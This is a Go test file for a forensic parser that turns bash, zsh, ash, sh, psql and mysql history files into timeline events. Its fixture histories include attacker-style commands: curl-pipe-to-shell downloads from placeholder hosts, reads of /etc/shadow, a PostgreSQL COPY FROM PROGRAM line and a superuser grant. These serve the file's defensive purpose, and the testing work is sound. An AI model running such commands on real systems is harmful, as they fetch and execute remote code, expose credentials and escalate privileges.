package bashhistory

import (
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func writeFile(t *testing.T, name, body string) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestDetect_OnlyTheShellHistoryName(t *testing.T) {
	p := New()
	for _, ok := range []string{
		".bash_history", "root/.bash_history", `[root]\root\.bash_history`, "home/alice/.BASH_HISTORY",
		"bash_history", "Ubuntu/bash_history", "home/alice/bash_history",
		"bash_history.txt", "home/alice/BASH_HISTORY.TXT", "root_bash_history.txt", "alice-bash_history",
		".ash_history", "root/.ash_history", "ash_history",
		".zsh_history", "root/.zsh_history", "zsh_history", "zsh_history.txt",
		".sh_history", "root/.sh_history", "sh_history",
		".psql_history", "var/lib/postgresql/.psql_history", "psql_history", "var/lib/postgresql/psql_history",
		".mysql_history", "root/.mysql_history", "mysql_history",
	} {
		if !p.Detect(ok) {
			t.Errorf("Detect(%q) = false, want true", ok)
		}
	}
	for _, no := range []string{"history", "ConsoleHost_history.txt", ".bash_history.bak", ".ash_history.bak", ".zsh_history.old", "bash_history.gz", "bash_history.json"} {
		if p.Detect(no) {
			t.Errorf("Detect(%q) = true, want false", no)
		}
	}
	if p.DetectContent([]byte("ls -la\n")) {
		t.Error("DetectContent claimed a plain text file; history has no signature and must not be sniffed")
	}
}

func TestConfirmContent_AcceptsHistoryAndRejectsBinaryStructuredFiles(t *testing.T) {
	p := New()
	for _, valid := range [][]byte{
		[]byte("ls -la\ncat /etc/passwd\n"),
		[]byte("#1634550000\nsystemctl start postgresql\n"),
		[]byte(": 1735450800:0;curl -s http://198.51.100.1/x.sh | sh\n"),
		[]byte("ALTER USER app WITH SUPERUSER;\n"),
		[]byte("[ -f /tmp/a ] && echo ok\n"),
		[]byte("[2024-05-01 12:34:56] whoami\n"),
	} {
		if !p.ConfirmContent(valid) {
			t.Errorf("ConfirmContent(%q) = false, want true", string(valid))
		}
	}
	for _, invalid := range [][]byte{
		nil,
		[]byte("   \n\t\n"),
		[]byte("\x7fELF\x02\x01\x01\x00"),
		[]byte("PK\x03\x04zipdata"),
		[]byte("binary\x00with\x00nuls"),
		[]byte(`{"FlowId":"F.1","Command":"ls"}`),
		[]byte(`[{"cmd":"id"}]`),
		[]byte("<?xml version=\"1.0\"?><root/>"),
		[]byte("<!DOCTYPE html><html><body>hi</body></html>"),
		[]byte("<Event><System/></Event>\n"),
		[]byte("Timestamp,Host,User,Command\n2026-01-01T00:00:00Z,web01,root,id\n"),
	} {
		if p.ConfirmContent(invalid) {
			t.Errorf("ConfirmContent(%q) = true, want false", string(invalid))
		}
	}
}

func TestParse_DotlessHistoryVariants(t *testing.T) {
	res, err := New().ParseWithContext(
		writeFile(t, "bash_history", "whoami\nid\n"),
		parsers.ParseContext{EvidencePath: "Ubuntu/bash_history"},
	)
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Events) != 2 || res.Events[0].ProcessName != "bash" || res.Events[0].Extra["history_shell"] != "bash" {
		t.Fatalf("dotless bash_history events = %+v", res.Events)
	}

	zres, err := New().ParseWithContext(
		writeFile(t, "zsh_history", ": 1735450800:0;uname -a\n"),
		parsers.ParseContext{EvidencePath: "home/alice/zsh_history"},
	)
	if err != nil {
		t.Fatal(err)
	}
	if len(zres.Events) != 1 || zres.Events[0].ProcessName != "zsh" || zres.Events[0].User != "alice" {
		t.Fatalf("dotless zsh_history events = %+v", zres.Events)
	}

	pres, err := New().ParseWithContext(
		writeFile(t, "psql_history", "SELECT version();\n"),
		parsers.ParseContext{EvidencePath: "var/lib/postgresql/psql_history"},
	)
	if err != nil {
		t.Fatal(err)
	}
	if len(pres.Events) != 1 || pres.Events[0].ProcessName != "psql" || pres.Events[0].User != "postgres" {
		t.Fatalf("dotless psql_history events = %+v", pres.Events)
	}
}

func TestParse_WithoutEpochLinesEventsAreUndated(t *testing.T) {
	body := "ls -la\n\ncat /etc/shadow\n   \nwhoami\n"
	res, err := New().Parse(writeFile(t, ".bash_history", body))
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("events = %d, want 3 (blank lines are not commands)", len(res.Events))
	}
	for i, ev := range res.Events {
		if !ev.Timestamp.IsZero() {
			t.Errorf("event %d has timestamp %v; a history with no epoch lines must stay undated", i, ev.Timestamp)
		}
		if ev.Extra["timestamp_known"] != "false" {
			t.Errorf("event %d timestamp_known = %q, want false", i, ev.Extra["timestamp_known"])
		}
		if ev.EventType != model.EventBashHistoryCommand || ev.ArtifactType != model.ArtifactBashHistory {
			t.Errorf("event %d type/artifact = %q/%q", i, ev.EventType, ev.ArtifactType)
		}
	}
	// Line numbers count blank lines, so the reference matches what an
	// examiner sees opening the file.
	if got := res.Events[1].SourceReference; got != "line:3" {
		t.Errorf("third command source reference = %q, want line:3", got)
	}
	if got := res.Events[2].CommandLine; got != "whoami" {
		t.Errorf("last command = %q, want whoami", got)
	}
}

func TestParse_EpochLineSetsTheTimestampForOnlyTheNextCommand(t *testing.T) {
	// 1634550000 is 2021-10-18T09:40:00Z (checked with time.Unix below)
	body := "#1634550000\nsystemctl start postgresql\nmsfconsole\n#1634550060\nwhoami\n"
	res, err := New().Parse(writeFile(t, ".bash_history", body))
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("events = %d, want 3", len(res.Events))
	}
	want := []time.Time{
		time.Unix(1634550000, 0).UTC(),
		{}, // the second command has no epoch line of its own
		time.Unix(1634550060, 0).UTC(),
	}
	for i, ev := range res.Events {
		if !ev.Timestamp.Equal(want[i]) && !(want[i].IsZero() && ev.Timestamp.IsZero()) {
			t.Errorf("event %d timestamp = %v, want %v", i, ev.Timestamp, want[i])
		}
	}
	if res.Events[0].Extra["timestamp_known"] != "true" || res.Events[1].Extra["timestamp_known"] != "false" {
		t.Errorf("timestamp_known flags wrong: %q, %q", res.Events[0].Extra["timestamp_known"], res.Events[1].Extra["timestamp_known"])
	}
}

func TestParse_HashPrefixedCommandIsNotATimestamp(t *testing.T) {
	// A real comment that is not all digits must stay a command, and a
	// digit-only "#" line is a timestamp, never a command.
	body := "# check the box\n#12x\n#1634550000\nid\n"
	res, err := New().Parse(writeFile(t, ".bash_history", body))
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("events = %d, want 3 (two comments plus id)", len(res.Events))
	}
	if res.Events[0].CommandLine != "# check the box" || res.Events[1].CommandLine != "#12x" {
		t.Errorf("comments were mangled: %q, %q", res.Events[0].CommandLine, res.Events[1].CommandLine)
	}
	if res.Events[2].Timestamp.IsZero() {
		t.Error("the command after the epoch line lost its timestamp")
	}
}

func TestParse_NeverUsesTheFileModificationTime(t *testing.T) {
	p := writeFile(t, ".bash_history", "id\n")
	old := time.Date(2019, 1, 1, 0, 0, 0, 0, time.UTC)
	if err := os.Chtimes(p, old, old); err != nil {
		t.Fatal(err)
	}
	res, err := New().Parse(p)
	if err != nil {
		t.Fatal(err)
	}
	if !res.Events[0].Timestamp.IsZero() {
		t.Errorf("mtime %v leaked into the event as %v", old, res.Events[0].Timestamp)
	}
}

func TestParse_InvalidUTF8IsKeptNotDropped(t *testing.T) {
	res, err := New().Parse(writeFile(t, ".bash_history", "echo \xff\xfe\nls\n"))
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("events = %d, want 2; a line with bad bytes must not be lost", len(res.Events))
	}
	if !strings.Contains(res.Events[0].CommandLine, "\uFFFD") {
		t.Errorf("bad bytes were not replaced: %q", res.Events[0].CommandLine)
	}
}

func TestLinuxUserFromEvidencePath(t *testing.T) {
	cases := map[string]string{
		"Horcrux.E01:[ext4]/[root]/root/.bash_history": "root",
		"img/[root]/home/alice/.bash_history":          "alice",
		"img/[root]/home/alice/projects/.bash_history": "alice",
		"home/bob/.bash_history":                       "bob",
		`img\home\carol\.bash_history`:                 "carol",
		"/abs/path/home/dave/.bash_history":            "", // absolute server paths are never attributed
		"C:/Users/eve/.bash_history":                   "", // Windows layout is not a Linux home
		"img/var/log/.bash_history":                    "", // no account in the path
		"img/home/.bash_history":                       "", // "home" is the file's parent, not an account
		"":                                             "",
	}
	for in, want := range cases {
		if got := linuxUserFromEvidencePath(in); got != want {
			t.Errorf("linuxUserFromEvidencePath(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestParseWithContext_AttributesUserAndRecordsWhy(t *testing.T) {
	p := writeFile(t, ".bash_history", "id\n")
	res, err := New().ParseWithContext(p, parsers.ParseContext{EvidencePath: "img/[root]/home/alice/.bash_history"})
	if err != nil {
		t.Fatal(err)
	}
	ev := res.Events[0]
	if ev.User != "alice" || ev.Extra["user_from_path"] != "alice" {
		t.Errorf("user = %q, user_from_path = %q, want alice", ev.User, ev.Extra["user_from_path"])
	}
	if !strings.Contains(ev.Extra["records_execution"], "false") {
		t.Error("the event must say it does not prove execution")
	}
}

// Real-sample test: a Linux root .bash_history. Skipped
// unless TRACEFALL_REAL_BASH points at an extracted copy. The sample is
// not committed; the SHA-256 pins that the test runs on the exact file.
func TestReal_RootBashHistory(t *testing.T) {
	path := os.Getenv("TRACEFALL_REAL_BASH")
	if path == "" {
		t.Skip("set TRACEFALL_REAL_BASH to an extracted root .bash_history to run")
	}
	raw, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	sum := sha256.Sum256(raw)
	const wantSHA = "72bf674c19303326c0c9b52e49418a29c1ed8761b8f128c29bdf41e23e570cc4"
	if got := hex.EncodeToString(sum[:]); got != wantSHA {
		t.Fatalf("sample sha256 = %s, want %s: this is not the pinned sample", got, wantSHA)
	}
	res, err := New().ParseWithContext(path, parsers.ParseContext{EvidencePath: "Horcrux.E01:[ext4]/[root]/root/.bash_history"})
	if err != nil {
		t.Fatal(err)
	}
	// 95 non-blank lines, and the file has no epoch lines, so none is dated.
	if len(res.Events) != 95 {
		t.Fatalf("events = %d, want 95 (one per non-blank line)", len(res.Events))
	}
	for _, ev := range res.Events {
		if !ev.Timestamp.IsZero() || ev.User != "root" {
			t.Fatalf("event %q: timestamp %v user %q, want undated and root", ev.CommandLine, ev.Timestamp, ev.User)
		}
	}
	if res.Events[0].CommandLine != "msfconsole" || res.Events[len(res.Events)-1].CommandLine != "pwd" {
		t.Errorf("first/last command = %q / %q, want msfconsole / pwd",
			res.Events[0].CommandLine, res.Events[len(res.Events)-1].CommandLine)
	}
}

func TestParse_AshZshAndShHistoryVariants(t *testing.T) {
	// Ash history (Alpine / BusyBox)
	ashRes, err := New().ParseWithContext(writeFile(t, ".ash_history", "id\nwhoami\n"), parsers.ParseContext{EvidencePath: "root/.ash_history"})
	if err != nil {
		t.Fatal(err)
	}
	if len(ashRes.Events) != 2 {
		t.Fatalf("ash events = %d, want 2", len(ashRes.Events))
	}
	if ashRes.Events[0].ProcessName != "ash" || ashRes.Events[0].User != "root" || !ashRes.Events[0].Timestamp.IsZero() {
		t.Errorf("ash event 0 = %+v", ashRes.Events[0])
	}
	if !strings.Contains(ashRes.Events[0].Extra["timestamp_basis"], "ash history") || !strings.Contains(ashRes.Events[0].Extra["records_execution"], "ash writes") {
		t.Errorf("ash metadata = %v", ashRes.Events[0].Extra)
	}

	// Zsh extended history format + plain zsh line
	zshBody := ": 1735450800:0;cat /etc/shadow\n: 1735450865:12;curl -s https://example.invalid/run.sh | sh\nplain_cmd\n"
	zshRes, err := New().ParseWithContext(writeFile(t, ".zsh_history", zshBody), parsers.ParseContext{EvidencePath: "root/.zsh_history"})
	if err != nil {
		t.Fatal(err)
	}
	if len(zshRes.Events) != 3 {
		t.Fatalf("zsh events = %d, want 3", len(zshRes.Events))
	}
	e0 := zshRes.Events[0]
	if e0.ProcessName != "zsh" || e0.CommandLine != "cat /etc/shadow" || !e0.Timestamp.Equal(time.Unix(1735450800, 0).UTC()) || e0.Extra["timestamp_known"] != "true" || e0.Extra["elapsed_seconds"] != "0" {
		t.Errorf("zsh extended event 0 = %+v", e0)
	}
	e1 := zshRes.Events[1]
	if e1.CommandLine != "curl -s https://example.invalid/run.sh | sh" || !e1.Timestamp.Equal(time.Unix(1735450865, 0).UTC()) || e1.Extra["elapsed_seconds"] != "12" {
		t.Errorf("zsh extended event 1 = %+v", e1)
	}
	e2 := zshRes.Events[2]
	if e2.CommandLine != "plain_cmd" || !e2.Timestamp.IsZero() || e2.Extra["timestamp_known"] != "false" {
		t.Errorf("zsh plain event 2 = %+v", e2)
	}

	// Sh history
	shRes, err := New().Parse(writeFile(t, ".sh_history", "uname -a\n"))
	if err != nil {
		t.Fatal(err)
	}
	if len(shRes.Events) != 1 || shRes.Events[0].ProcessName != "sh" {
		t.Errorf("sh event = %+v", shRes.Events)
	}

	// Database CLI histories (.psql_history and .mysql_history)
	psqlRes, err := New().ParseWithContext(
		writeFile(t, ".psql_history", "ALTER USER app WITH SUPERUSER;\nCOPY cmd FROM PROGRAM 'id';\n"),
		parsers.ParseContext{EvidencePath: "var/lib/postgresql/.psql_history"},
	)
	if err != nil {
		t.Fatal(err)
	}
	if len(psqlRes.Events) != 2 || psqlRes.Events[0].ProcessName != "psql" || psqlRes.Events[0].Extra["history_shell"] != "psql" || psqlRes.Events[0].User != "postgres" {
		t.Errorf("psql events = %+v", psqlRes.Events)
	}

	mysqlRes, err := New().ParseWithContext(
		writeFile(t, ".mysql_history", "SHOW DATABASES;\nSELECT user FROM mysql.user;\n"),
		parsers.ParseContext{EvidencePath: "root/.mysql_history"},
	)
	if err != nil {
		t.Fatal(err)
	}
	if len(mysqlRes.Events) != 2 || mysqlRes.Events[0].ProcessName != "mysql" || mysqlRes.Events[0].Extra["history_shell"] != "mysql" || mysqlRes.Events[0].User != "root" {
		t.Errorf("mysql events = %+v", mysqlRes.Events)
	}
}

func TestParse_BracketedISOTimestampsInExportedHistoryTxt(t *testing.T) {
	body := "" +
		"[2024-05-01 12:34:56] whoami\n" +
		"[2024-05-01 12:35:10] curl -s http://198.51.100.10/stage.sh | bash\n" +
		"#1714567000\n" +
		"uname -a\n" +
		"[ -f /tmp/check ] && echo ok\n"
	res, err := New().ParseWithContext(
		writeFile(t, "bash_history.txt", body),
		parsers.ParseContext{EvidencePath: "home/alice/bash_history.txt"},
	)
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Events) != 4 {
		t.Fatalf("events = %d, want 4", len(res.Events))
	}

	e0 := res.Events[0]
	want0 := time.Date(2024, 5, 1, 12, 34, 56, 0, time.UTC)
	if !e0.Timestamp.Equal(want0) || e0.CommandLine != "whoami" || e0.Extra["timestamp_known"] != "true" || e0.User != "alice" || e0.ProcessName != "bash" {
		t.Errorf("event 0 = %+v", e0)
	}

	e1 := res.Events[1]
	want1 := time.Date(2024, 5, 1, 12, 35, 10, 0, time.UTC)
	if !e1.Timestamp.Equal(want1) || e1.CommandLine != "curl -s http://198.51.100.10/stage.sh | bash" || e1.Extra["timestamp_known"] != "true" {
		t.Errorf("event 1 = %+v", e1)
	}

	e2 := res.Events[2]
	want2 := time.Unix(1714567000, 0).UTC()
	if !e2.Timestamp.Equal(want2) || e2.CommandLine != "uname -a" || e2.Extra["timestamp_known"] != "true" {
		t.Errorf("event 2 = %+v", e2)
	}

	// Shell test bracket expression must NOT be mistaken for a timestamp prefix.
	e3 := res.Events[3]
	if !e3.Timestamp.IsZero() || e3.CommandLine != "[ -f /tmp/check ] && echo ok" || e3.Extra["timestamp_known"] != "false" {
		t.Errorf("event 3 = %+v", e3)
	}

	// Exported zsh_history.txt sets ProcessName="zsh" and parses bracketed ISO lines.
	zres, err := New().ParseWithContext(
		writeFile(t, "zsh_history.txt", "[2024-05-01 13:00:00] id\n"),
		parsers.ParseContext{EvidencePath: "root/zsh_history.txt"},
	)
	if err != nil {
		t.Fatal(err)
	}
	if len(zres.Events) != 1 || zres.Events[0].ProcessName != "zsh" || zres.Events[0].CommandLine != "id" || zres.Events[0].User != "root" {
		t.Fatalf("zsh_history.txt events = %+v", zres.Events)
	}
	wantZ := time.Date(2024, 5, 1, 13, 0, 0, 0, time.UTC)
	if !zres.Events[0].Timestamp.Equal(wantZ) {
		t.Errorf("zsh_history.txt timestamp = %v, want %v", zres.Events[0].Timestamp, wantZ)
	}
}
